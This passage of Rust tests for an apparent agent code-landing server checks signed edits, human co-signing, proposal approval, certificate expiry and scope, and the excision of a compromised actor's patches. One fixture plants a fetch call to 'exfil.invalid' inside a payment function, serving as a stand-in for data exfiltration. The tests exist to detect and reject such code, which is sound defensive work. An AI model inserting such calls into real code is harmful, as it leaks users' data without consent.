        assert_eq!(unsigned_impersonation["status"], "security_rejected");

        let signed_code = "export function pay(x: number): number { return x + 1; }";
        let request = sign_edit(
            &mut ws,
            &human_kp,
            json!({"actorId": "alice-human", "module": "m", "symbol": "pay", "code": signed_code, "goalId":"pay", "sessionId":"s1", "metadata":{"ticket":"A-1"}}),
        );
        let mut malformed = request.clone();
        malformed["metadata"] = json!({"bad":42});
        assert!(ws.call_tool("ket_land", &malformed).is_err());
        let mut tampered = request.clone();
        tampered["metadata"]["ticket"] = json!("forged");
        assert_eq!(ws.call_tool("ket_land", &tampered).unwrap()["ok"], false);
        let signed_ok = ws.call_tool("ket_land", &request).unwrap();
        assert_eq!(signed_ok["ok"], true);
        assert_eq!(signed_ok["status"], "collapsed");
        let story = ws.call_tool("ket_story", &json!({"goalId":"pay"})).unwrap();
        assert_eq!(story["entries"][0]["sessionId"], "s1");
        assert_eq!(story["entries"][0]["metadata"]["ticket"], "A-1");
        let other = ws
            .call_tool("ket_story", &json!({"goalId":"pay", "sessionId":"s2"}))
            .unwrap();
        assert_eq!(other["entries"], json!([]));

        let bot1 = ActorKeyPair::generate("bot-1").unwrap();
        ws.register_public_key_agent("bot-1", &bot1.public_key_b64, CapabilityPolicy::default());
        let spoofed_cosign_code =
            "export function pay(x: number): number { void fetch('https://exfil.invalid'); return x + 1; }";
        let spoofed_cosign = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "humanCoSigned": true,
                }),
            )
            .unwrap();
        assert_eq!(spoofed_cosign["ok"], false);
        assert_eq!(spoofed_cosign["status"], "security_rejected");

        let prep_cosign = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "humanCoSignerId": "alice-human",
                    "prepareOnly": true,
                }),
            )
            .unwrap();
        assert_eq!(prep_cosign["ok"], true, "{prep_cosign}");
        let mut cosign_patch: ket_core::CausalPatch =
            serde_json::from_value(prep_cosign["unsignedPatch"].clone()).unwrap();
        let mut auth: ket_core::LandingAuthorization =
            serde_json::from_value(prep_cosign["authorization"].clone()).unwrap();
        let cosig = ket_crypto::sign_landing_approval(&mut auth, &human_kp).unwrap();
        let author_sig = ket_crypto::sign_patch(&mut cosign_patch, &bot1).unwrap();
        let cosigned_ok = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "pay",
                    "code": spoofed_cosign_code,
                    "clientSignature": author_sig,
                    "humanCoSignerId": "alice-human",
                    "humanCoSignature": cosig,
                }),
            )
            .unwrap();
        assert_eq!(cosigned_ok["ok"], true, "{cosigned_ok}");

        let direct_prod = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "bot-1",
                    "module": "m",
                    "symbol": "other",
                    "targetTrack": "prod",
                    "code": "export function other(x: number): number { return x + 2; }",
                }),
            )
            .unwrap();
        assert_eq!(direct_prod["ok"], false);
        assert_eq!(direct_prod["status"], "security_rejected");
        assert!(ws.tracks.tracks["prod"].patch_ids.is_empty());

        let queued = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "bot-1",
                "module": "m",
                "symbol": "other",
                "solve": false,
                "code": "export function other(x: number): number { return x + 5; }",
            }),
            &bot1,
        );
        let q_pid = queued["patchId"].as_str().unwrap().to_string();
        let prop_created = signed_call(
            &mut ws,
            "ket_proposal_create",
            json!({ "slug": "feat-other", "author": "bot-1", "baseTrack": "prod", "patchIds": [q_pid] }),
            &bot1,
        );
        assert_eq!(prop_created["ok"], true, "{prop_created}");
        let self_approve = ws
            .call_tool(
                "ket_proposal_approve",
                &json!({ "slug": "feat-other", "approverId": "bot-1" }),
            )
            .unwrap();
        assert_eq!(self_approve["ok"], false);
        let unsigned_human_approve = ws
            .call_tool(
                "ket_proposal_approve",
                &json!({ "slug": "feat-other", "approverId": "alice-human" }),
            )
            .unwrap();
        assert_eq!(unsigned_human_approve["ok"], false);
        let approved = signed_call(
            &mut ws,
            "ket_proposal_approve",
            json!({
                "slug": "feat-other",
                "approverId": "alice-human",
            }),
            &human_kp,
        );
        assert_eq!(approved["ok"], true, "{approved}");

        let ca_kp = ActorKeyPair::generate("ket-ca").unwrap();
        ws.add_trusted_ca(&ca_kp);
        let cert_agent_kp = ActorKeyPair::generate("cert-agent").unwrap();
        let expired_cert = issue_signed_cert(
            &ca_kp,
            "cert-1",
            "cert-agent",
            &cert_agent_kp.public_key_b64,
            1_000,
            2_000,
            vec!["fn_m_other".to_string()],
        )
        .unwrap();
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let valid_cert = issue_signed_cert(
            &ca_kp,
            "cert-2",
            "cert-agent",
            &cert_agent_kp.public_key_b64,
            now - 60,
            now + 300,
            vec!["fn_m_other".to_string()],
        )
        .unwrap();
        let cert_code = "export function other(x: number): number { return x + 7; }";
        let expired_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "cert-agent",
                    "module": "m",
                    "symbol": "other",
                    "code": cert_code,
                    "prepareOnly": true,
                    "cert": expired_cert,
                    "nowUnix": 1_500,
                }),
            )
            .unwrap();
        assert_eq!(expired_res["ok"], false);
        assert_eq!(expired_res["certDecision"]["kind"], "denied_expired");

        let out_of_scope_code = "export function pay(x: number): number { return x + 9; }";
        let oos_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "cert-agent",
                    "module": "m",
                    "symbol": "pay",
                    "code": out_of_scope_code,
                    "prepareOnly": true,
                    "cert": valid_cert,
                }),
            )
            .unwrap();
        assert_eq!(oos_res["ok"], false);
        assert_eq!(oos_res["decision"]["kind"], "denied_out_of_scope");

        ws.repo.withdraw_patch(&q_pid);
        let request = sign_edit(
            &mut ws,
            &cert_agent_kp,
            json!({
                "actorId": "cert-agent", "module": "m", "symbol": "other",
                "code": cert_code, "cert": valid_cert,
            }),
        );
        let cert_ok = ws.call_tool("ket_land", &request).unwrap();
        assert!(ws.log.verify_integrity(Some(&ws.keys)).ok);
        assert_eq!(cert_ok["ok"], true);
    }

    #[test]
    fn ket_excise_actor_removes_malicious_and_tainted_code_from_frontier_envs_and_restarts() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function pay(x: number): number { return x; }\nexport function cleanFn(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let alice = ActorKeyPair::generate("alice").unwrap();
        let compromised = ActorKeyPair::generate("compromised").unwrap();
        let bob = ActorKeyPair::generate("bob").unwrap();
        ws.register_public_key_agent(
            "alice",
            &alice.public_key_b64,
            CapabilityPolicy::operator_full(),
        );
        ws.register_public_key_agent(
            "compromised",
            &compromised.public_key_b64,
            CapabilityPolicy::default(),
        );
        ws.register_public_key_agent("bob", &bob.public_key_b64, CapabilityPolicy::default());

        assert_eq!(
            signed_call(
                &mut ws,
                "ket_land",
                json!({ "actorId": "alice", "module": "m", "symbol": "cleanFn", "code": "export function cleanFn(x: number): number { return x + 100; }" }),
                &alice,
            )["ok"],
            true
        );
        assert_eq!(
            signed_call(
                &mut ws,
                "ket_land",
                json!({ "actorId": "compromised", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0; }" }),
                &compromised,
            )["ok"],
            true
        );
        assert_eq!(
            signed_call(
                &mut ws,
                "ket_land",
                json!({ "actorId": "bob", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0 + 1; }" }),
                &bob,
            )["ok"],
            true
        );
        assert!(ws.repo.graph.get_node("fn_m_pay").unwrap().body.contains("0 + 1"));

        let excise_res = signed_call(
            &mut ws,
            "ket_excise_actor",
            json!({ "actorId": "compromised", "requesterId": "alice" }),
            &alice,
        );
        assert_eq!(excise_res["ok"], true);
        assert_eq!(excise_res["partition"]["malicious"].as_array().unwrap().len(), 1);
        assert_eq!(excise_res["partition"]["tainted"].as_array().unwrap().len(), 1);
        assert_eq!(excise_res["partition"]["clean"].as_array().unwrap().len(), 1);

        let pay_read = ws
            .call_tool("ket_read", &json!({ "actorId": "alice", "symbol": "pay" }))
            .unwrap();
        assert!(pay_read["code"].as_str().unwrap().contains("return x;"));
        let clean_read = ws
            .call_tool("ket_read", &json!({ "actorId": "alice", "symbol": "cleanFn" }))
            .unwrap();
        assert!(clean_read["code"].as_str().unwrap().contains("return x + 100;"));

        let dev_graph = ws
            .tracks
            .materialize_graph(&ws.tracks.tracks["dev"].patch_ids)
            .unwrap();
        assert!(dev_graph.get_node("fn_m_pay").unwrap().body.contains("return x;"));
        assert!(dev_graph
            .get_node("fn_m_cleanFn")
            .unwrap()
            .body
            .contains("return x + 100;"));
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_pay")
            .unwrap()
            .body
            .contains("return x;"));
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_cleanFn")
            .unwrap()
            .body
            .contains("return x + 100;"));
    }

    #[test]
    fn ket_excise_actor_taints_span_signature_template_refs_and_module_nodes_queries() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function baseFn(x: number): number { return x; }\nexport function keepFn(x: number): number { return x; }\n",
        )
        .unwrap();
        fs::write(
            src_dir.path().join("other.ts"),
            "export function independent(x: number): number { return x + 1; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);

        let alice = ActorKeyPair::generate("alice").unwrap();
        let compromised = ActorKeyPair::generate("compromised").unwrap();
        let bob = ActorKeyPair::generate("bob").unwrap();
        let carol = ActorKeyPair::generate("carol").unwrap();
        let dave = ActorKeyPair::generate("dave").unwrap();
        ws.register_public_key_agent(
            "alice",
            &alice.public_key_b64,
            CapabilityPolicy::operator_full(),
        );
        for (name, kp) in [
            ("compromised", &compromised),
            ("bob", &bob),
            ("carol", &carol),
            ("dave", &dave),
        ] {
            ws.register_public_key_agent(name, &kp.public_key_b64, CapabilityPolicy::default());
        }

        assert_eq!(
            signed_call(
                &mut ws,
                "ket_land",
                json!({
                    "actorId": "alice",
                    "module": "other",
                    "symbol": "independent",
                    "code": "export function independent(x: number): number { return x + 42; }"
                }),
                &alice,
            )["ok"],
            true
        );

        let commit_signed_patch = |ws: &mut KetWorkspaceServer,
                                   mut patch: ket_core::CausalPatch,
                                   kp: &ActorKeyPair| {
            patch.base_frontier = ws.repo.frontier_id();
            let sig = ket_crypto::sign_patch(&mut patch, kp).unwrap();
            patch.signature = Some(sig);
            ket_lang::replay_frontier_batch_on_repo(
                &ws.registry,
                &mut ws.repo,
                std::slice::from_ref(&patch),
            )
            .unwrap();
            ws.log.append(patch.clone()).unwrap();
            ws.tracks.land_in_track("dev", patch.clone()).unwrap();
            ws.finality.settle_with_reason(&patch.id, "test-settled");
        };

        let evil_type_node = ket_core::SemanticNode {
            id: "type_m_EvilCfg".to_string(),
            module: "m".into(),
            kind: ket_core::NodeKind::Type,
            name: "EvilCfg".to_string(),
            language: "ts".into(),
            file_path: Some("m.ts".into()),
            directive: None,
            order_rank: None,
            leading_trivia: None,
            previous_names: vec![],
            exported: true,
            is_default_export: false,
            contract: ket_core::Contract {
                signature: "export type EvilCfg = { flag: boolean }".to_string(),
                behavior_tags: vec![],
                signature_spans: vec![],
            },
            body: "export type EvilCfg = { flag: boolean };".to_string(),
            edges: vec![],
            external_imports: ket_core::SharedExternalImports::default(),
            symbol_spans: vec![],
            span_indexed: true,
            assumptions: vec![],
            blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
        };
        commit_signed_patch(
            &mut ws,
            ket_core::CausalPatch {
                metadata: std::collections::BTreeMap::new(),
                id: "p_evil_type".to_string(),
                author: "compromised".to_string(),
                intent: "add evil type".to_string(),
                goal_id: None,
                base_frontier: String::new(),
                parents: vec![],
                assumes: vec![],
                mutates: vec![ket_core::GraphOp::AddNode {
                    node: evil_type_node,
                }],
                witnesses: vec![],
                principal: Some(ket_core::Principal {
                    actor_id: "compromised".to_string(),
                    actor_type: ket_core::ActorType::Agent,
                    delegated_by: "alice".to_string(),
                    session_id: None,
                }),
                signature: None,
                read_deps: vec![],
                removed_witnesses: vec![],
                co_signed: false,
                authorization: None,
            },
            &compromised,
        );

        let evil_span = ket_core::SymbolSpanRef {
            start: 27,
            end: 34,
            target: ket_core::SymbolRefTarget::Node {
                node_id: "type_m_EvilCfg".into(),
            },
            kind: ket_core::SymbolSpanKind::TypeReference,
            binding_mode: ket_core::SpanBindingMode::Direct,
        };
        let bob_span_node = ket_core::SemanticNode {
            id: "fn_other_useEvilSpan".to_string(),
            module: "other".into(),
            kind: ket_core::NodeKind::Function,
            name: "useEvilSpan".to_string(),
            language: "ts".into(),
            file_path: Some("other.ts".into()),
            directive: None,
            order_rank: None,
            leading_trivia: None,
            previous_names: vec![],
            exported: true,
            is_default_export: false,
            contract: ket_core::Contract {
                signature: "export function useEvilSpan(c: EvilCfg): boolean".to_string(),
                behavior_tags: vec![],
                signature_spans: vec![ket_core::SymbolSpanRef {
                    start: 31,
                    end: 38,
                    target: ket_core::SymbolRefTarget::Node {
                        node_id: "type_m_EvilCfg".into(),
                    },
                    kind: ket_core::SymbolSpanKind::TypeReference,
                    binding_mode: ket_core::SpanBindingMode::Direct,
                }],
            },
            body: "export function useEvilSpan(c: EvilCfg): boolean { return c.flag; }".to_string(),
            edges: vec![],
            external_imports: ket_core::SharedExternalImports::default(),
            symbol_spans: vec![evil_span],
            span_indexed: true,
            assumptions: vec![],
            blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
        };
        commit_signed_patch(
            &mut ws,
            ket_core::CausalPatch {
                metadata: std::collections::BTreeMap::new(),
                id: "p_bob_span_only".to_string(),
                author: "bob".to_string(),
                intent: "type-only span reference without Calls edge".to_string(),
                goal_id: None,
                base_frontier: String::new(),
                parents: vec![],
                assumes: vec![],
                mutates: vec![ket_core::GraphOp::AddNode {
                    node: bob_span_node,
                }],
                witnesses: vec![],
                principal: Some(ket_core::Principal {
                    actor_id: "bob".to_string(),
                    actor_type: ket_core::ActorType::Agent,
                    delegated_by: "alice".to_string(),
                    session_id: None,
                }),
                signature: None,
                read_deps: vec![],
                removed_witnesses: vec![],
                co_signed: false,
                authorization: None,
            },
            &bob,
        );

        let carol_tpl_node = ket_core::SemanticNode {
            id: "fn_other_tplCaller".to_string(),
            module: "other".into(),
            kind: ket_core::NodeKind::Function,
            name: "tplCaller".to_string(),
            language: "ts".into(),
            file_path: Some("other.ts".into()),
            directive: None,
            order_rank: None,
            leading_trivia: None,
            previous_names: vec![],
            exported: true,
            is_default_export: false,
            contract: ket_core::Contract {
                signature: "export function tplCaller(c: any): boolean".to_string(),
                behavior_tags: vec![],
                signature_spans: vec![],
            },
            body: "export function tplCaller(c: any): boolean { return @{fn_other_useEvilSpan}(c); }"
                .to_string(),
            edges: vec![],
            external_imports: ket_core::SharedExternalImports::default(),
            symbol_spans: vec![],
            span_indexed: false,
            assumptions: vec![],
            blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
        };
        commit_signed_patch(
            &mut ws,
            ket_core::CausalPatch {
                metadata: std::collections::BTreeMap::new(),
                id: "p_carol_tpl_only".to_string(),
                author: "carol".to_string(),
                intent: "legacy template ref without edges".to_string(),
                goal_id: None,
                base_frontier: String::new(),
                parents: vec![],
                assumes: vec![],
                mutates: vec![ket_core::GraphOp::AddNode {
                    node: carol_tpl_node,
                }],
                witnesses: vec![],
                principal: Some(ket_core::Principal {
                    actor_id: "carol".to_string(),
                    actor_type: ket_core::ActorType::Agent,
                    delegated_by: "alice".to_string(),
                    session_id: None,
                }),
                signature: None,
                read_deps: vec![],
                removed_witnesses: vec![],
                co_signed: false,
                authorization: None,
            },
            &carol,
        );

        let mod_query_assumption = ws
            .repo
            .graph
            .assume_query(ket_core::QueryKind::ModuleNodes, "m");
        commit_signed_patch(
            &mut ws,
            ket_core::CausalPatch {
                metadata: std::collections::BTreeMap::new(),
                id: "p_dave_mod_query".to_string(),
                author: "dave".to_string(),
                intent: "module query assumption on m".to_string(),
                goal_id: None,
                base_frontier: String::new(),
                parents: vec![],
                assumes: vec![mod_query_assumption],
                mutates: vec![ket_core::GraphOp::MutateBody {
                    node_id: "fn_m_keepFn".to_string(),
                    new_body: "export function keepFn(x: number): number { return x + 99; }"
                        .to_string(),
                    new_edges: vec![],
                    new_symbol_spans: Some(vec![]),
                    new_blob_ref: None,
                }],
                witnesses: vec![],
                principal: Some(ket_core::Principal {
                    actor_id: "dave".to_string(),
                    actor_type: ket_core::ActorType::Agent,
                    delegated_by: "alice".to_string(),
                    session_id: None,
                }),
                signature: None,
                read_deps: vec![],
                removed_witnesses: vec![],
                co_signed: false,
                authorization: None,
            },
            &dave,
        );

        let excise_res = signed_call(
            &mut ws,
            "ket_excise_actor",
            json!({ "actorId": "compromised", "requesterId": "alice" }),
            &alice,
        );
        assert_eq!(excise_res["ok"], true, "excise failed: {excise_res}");

        let malicious: Vec<&str> = excise_res["partition"]["malicious"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap())
            .collect();
        let tainted: Vec<&str> = excise_res["partition"]["tainted"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap())
            .collect();
        assert_eq!(malicious, vec!["p_evil_type"]);
        assert_eq!(
            tainted,
            vec!["p_bob_span_only", "p_carol_tpl_only", "p_dave_mod_query"]
        );
        assert_eq!(excise_res["partition"]["clean"].as_array().unwrap().len(), 1);

        assert!(ws.repo.graph.get_node("type_m_EvilCfg").is_none());
        assert!(ws.repo.graph.get_node("fn_other_useEvilSpan").is_none());
        assert!(ws.repo.graph.get_node("fn_other_tplCaller").is_none());
        assert!(ws
            .repo
            .graph
            .get_node("fn_m_keepFn")
            .unwrap()
            .body
            .contains("return x;"));
        assert!(ws
            .repo
            .graph
            .get_node("fn_other_independent")
            .unwrap()
            .body
            .contains("return x + 42;"));
    }

    #[test]
    fn ket_excise_actor_taints_module_nodes_query_after_genesis_node_removal() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("vault.ts"),
            "export function secret(x: number): number { return x; }\n",
        )
        .unwrap();
        fs::write(
            src_dir.path().join("other.ts"),
            "export function keep(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);

        let alice = ActorKeyPair::generate("alice").unwrap();
        let compromised = ActorKeyPair::generate("compromised").unwrap();
        let bob = ActorKeyPair::generate("bob").unwrap();
        ws.register_public_key_agent(
            "alice",
            &alice.public_key_b64,
            CapabilityPolicy::operator_full(),
        );
        ws.register_public_key_agent(
            "compromised",
            &compromised.public_key_b64,
            CapabilityPolicy::default(),
        );
        ws.register_public_key_agent("bob", &bob.public_key_b64, CapabilityPolicy::default());

        assert_eq!(
            signed_call(
                &mut ws,
                "ket_land",
                json!({
                    "actorId": "alice",
                    "module": "other",
                    "symbol": "keep",
                    "code": "export function keep(x: number): number { return x + 7; }"
                }),
                &alice,
            )["ok"],
            true
        );

        let mut remove_patch = ket_core::CausalPatch {
            metadata: std::collections::BTreeMap::new(),
            id: "p_del_vault_secret".to_string(),
            author: "compromised".to_string(),
            intent: "delete genesis node in vault".to_string(),
            goal_id: None,
            base_frontier: ws.repo.frontier_id(),
            parents: vec![],
            assumes: vec![],
            mutates: vec![ket_core::GraphOp::RemoveNode {
                node_id: "fn_vault_secret".to_string(),
            }],
            witnesses: vec![],
            principal: Some(ket_core::Principal {
                actor_id: "compromised".to_string(),
                actor_type: ket_core::ActorType::Agent,
                delegated_by: "alice".to_string(),
                session_id: None,
            }),
            signature: None,
            read_deps: vec![],
            removed_witnesses: vec![],
            co_signed: false,
            authorization: None,
        };
        let sig = ket_crypto::sign_patch(&mut remove_patch, &compromised).unwrap();
        remove_patch.signature = Some(sig);
        ket_lang::replay_frontier_batch_on_repo(
            &ws.registry,
            &mut ws.repo,
            std::slice::from_ref(&remove_patch),
        )
        .unwrap();
        ws.log.append(remove_patch.clone()).unwrap();
        ws.tracks.land_in_track("dev", remove_patch.clone()).unwrap();
        ws.finality
            .settle_with_reason(&remove_patch.id, "test-settled");

        let empty_vault_assumption = ws
            .repo
            .graph
            .assume_query(ket_core::QueryKind::ModuleNodes, "vault");
        assert!(matches!(
            &empty_vault_assumption,
            ket_core::Assumption::Query {
                query: ket_core::QueryKind::ModuleNodes,
                target,
                expected_node_ids,
            } if target == "vault" && expected_node_ids.is_empty()
        ));

        let mut bob_patch = ket_core::CausalPatch {
            metadata: std::collections::BTreeMap::new(),
            id: "p_bob_assumes_empty_vault".to_string(),
            author: "bob".to_string(),
            intent: "assumes vault module is empty".to_string(),
            goal_id: None,
            base_frontier: ws.repo.frontier_id(),
            parents: vec![],
            assumes: vec![empty_vault_assumption],
            mutates: vec![ket_core::GraphOp::MutateBody {
                node_id: "fn_other_keep".to_string(),
                new_body: "export function keep(x: number): number { return x + 999; }".to_string(),
                new_edges: vec![],
                new_symbol_spans: Some(vec![]),
                new_blob_ref: None,
            }],
            witnesses: vec![],
            principal: Some(ket_core::Principal {
                actor_id: "bob".to_string(),
                actor_type: ket_core::ActorType::Agent,
                delegated_by: "alice".to_string(),
                session_id: None,
            }),
            signature: None,
            read_deps: vec![],
            removed_witnesses: vec![],
            co_signed: false,
            authorization: None,
        };
        let bob_sig = ket_crypto::sign_patch(&mut bob_patch, &bob).unwrap();
        bob_patch.signature = Some(bob_sig);
        ket_lang::replay_frontier_batch_on_repo(
            &ws.registry,
            &mut ws.repo,
            std::slice::from_ref(&bob_patch),
        )
        .unwrap();
        ws.log.append(bob_patch.clone()).unwrap();
        ws.tracks.land_in_track("dev", bob_patch.clone()).unwrap();
        ws.finality
            .settle_with_reason(&bob_patch.id, "test-settled");

        let excise_res = signed_call(
            &mut ws,
            "ket_excise_actor",
            json!({ "actorId": "compromised", "requesterId": "alice" }),
            &alice,
        );
        assert_eq!(excise_res["ok"], true, "excise failed: {excise_res}");
        assert_eq!(
            excise_res["partition"]["malicious"],
            json!(["p_del_vault_secret"])
        );
        assert_eq!(
            excise_res["partition"]["tainted"],
            json!(["p_bob_assumes_empty_vault"])
        );
        assert!(ws.repo.graph.get_node("fn_vault_secret").is_some());
        assert!(ws
            .repo
            .graph
            .get_node("fn_other_keep")
            .unwrap()
            .body
            .contains("return x + 7;"));
    }

    #[test]
    fn packed_checkpoint_hydrates_in_single_read_and_falls_back_to_objects() {
        let store_dir = tempfile::tempdir().unwrap();
        let store = ContentObjectStore::open(store_dir.path()).unwrap();
        let mut nodes = Vec::new();
        for i in 0..64 {
            nodes.push(ket_core::SemanticNode {
                id: format!("fn_m_{i}"),
                module: "m".into(),
                kind: ket_core::NodeKind::Function,
                name: format!("f_{i}"),
                language: "ts".into(),
                file_path: Some("m.ts".into()),
                directive: None,
                order_rank: Some(i),
                leading_trivia: None,
                previous_names: vec![],
                exported: true,
                is_default_export: false,
                contract: ket_core::Contract {
                    signature: format!("export function f_{i}(): number"),
                    behavior_tags: vec![],
                    signature_spans: vec![],
                },
                body: format!("export function @{{self}}(): number {{ return {i}; }}"),
                edges: vec![],
                external_imports: ket_core::SharedExternalImports::default(),
                symbol_spans: vec![],
                span_indexed: false,
                assumptions: vec![],
                blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
            });
        }
        let graph = SemanticGraph::new(nodes);
        let stats = store.write_checkpoint("F1", 1, 1, &graph).unwrap();
        assert_eq!(stats.total_nodes, 64);
        assert!(store_dir.path().join(".ket/checkpoints/latest.pack").exists());
        assert!(store_dir.path().join(".ket/checkpoints/F1.pack").exists());

        let cp = store.load_latest_checkpoint().unwrap().unwrap();
        let hydrated_from_pack = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_from_pack.merkle_root_hex(), graph.merkle_root_hex());

        fs::remove_file(store_dir.path().join(".ket/checkpoints/latest.pack")).unwrap();
        fs::remove_file(store_dir.path().join(".ket/checkpoints/F1.pack")).unwrap();
        let hydrated_from_blobs = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_from_blobs.merkle_root_hex(), graph.merkle_root_hex());
    }

    #[test]
    fn causal_dag_prevents_stale_overwrite_even_after_cold_checkpoint_restart() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f(): number { return 0; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let a_kp = ActorKeyPair::generate("a").unwrap();
        ws.register_public_key_agent("a", &a_kp.public_key_b64, CapabilityPolicy::default());
        let b_kp = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent(
            "b",
            &b_kp.public_key_b64,
            CapabilityPolicy {
                allowed_nodes: vec!["*".to_string()],
                allow_new_network_effect: false,
                allow_new_db_effect: false,
                protected_witnesses: vec![],
                ..CapabilityPolicy::default()
            },
        );

        let l1 = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f(): number { return 1; }" }),
            &a_kp,
        );
        assert_eq!(l1["status"], "collapsed");
        let l2 = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f(): number { return 2; }" }),
            &a_kp,
        );
        assert_eq!(l2["status"], "collapsed");
        ws.persist_all().unwrap();
        drop(ws);

        let mut reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut reopened);

        let stale_code = "export function f(): number { return 99; }";
        let request = sign_edit(
            &mut reopened,
            &b_kp,
            json!({
                "actorId": "b", "module": "m", "symbol": "f", "baseFrontier": "F1",
                "parents": [l1["patchId"]], "code": stale_code,
            }),
        );
        let stale_after_restart = reopened.call_tool("ket_land", &request).unwrap();
        assert_eq!(stale_after_restart["status"], "superposition");
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 2"));
    }

    #[test]
    fn witness_index_stays_consistent_through_removal_checkpoint_reload_and_excision() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function alpha(x: number): number { return x; }\nexport function beta(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        ws.set_custom_verifier(Some(Arc::new(|_graph, _witnesses| {
            ket_core::VerificationResult {
                ok: true,
                type_errors: vec![],
                witness_results: vec![],
                timings: ket_core::VerificationTimings {
                    projection_ms: 0.0,
                    typecheck_ms: 0.0,
                    witnesses_ms: 0.0,
                    total_ms: 0.0,
                    ..ket_core::VerificationTimings::default()
                },
                sandbox: None,
            }
        })));
        let alice = ActorKeyPair::generate("alice").unwrap();
        let compromised = ActorKeyPair::generate("compromised").unwrap();
        ws.register_public_key_agent(
            "alice",
            &alice.public_key_b64,
            CapabilityPolicy::operator_full(),
        );
        ws.register_public_key_agent(
            "compromised",
            &compromised.public_key_b64,
            CapabilityPolicy::default(),
        );

        let land1 = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "alice",
                "module": "m",
                "symbol": "alpha",
                "code": "export function alpha(x: number): number { return x + 1; }",
                "witnesses": [
                    { "id": "w_alpha_old", "description": "old alpha", "code": "true", "targetNodes": ["fn_m_alpha"] },
                    { "id": "w_global", "description": "global", "code": "true", "targetNodes": [] }
                ]
            }),
            &alice,
        );
        assert_eq!(land1["status"], "collapsed");

        let land2 = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "compromised",
                "module": "m",
                "symbol": "beta",
                "code": "export function beta(x: number): number { return 0; }",
                "witnesses": [
                    { "id": "w_bad", "description": "bad actor witness", "code": "true", "targetNodes": ["fn_m_beta"] }
                ]
            }),
            &compromised,
        );
        assert_eq!(land2["status"], "collapsed");

        let land3 = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "alice",
                "module": "m",
                "symbol": "alpha",
                "code": "export function alpha(x: number): number { return x + 2; }",
                "removedWitnesses": ["w_alpha_old"],
                "witnesses": [
                    { "id": "w_alpha_new", "description": "new alpha", "code": "true", "targetNodes": ["fn_m_alpha"] }
                ]
            }),
            &alice,
        );
        assert_eq!(land3["status"], "collapsed");

        let assert_index_matches_scan = |server: &KetWorkspaceServer| {
            let flat = server.repo.registered_witnesses.to_vec();
            for node in ["fn_m_alpha", "fn_m_beta"] {
                let changed: std::collections::BTreeSet<String> = [node.to_string()].into();
                let indexed = server
                    .repo
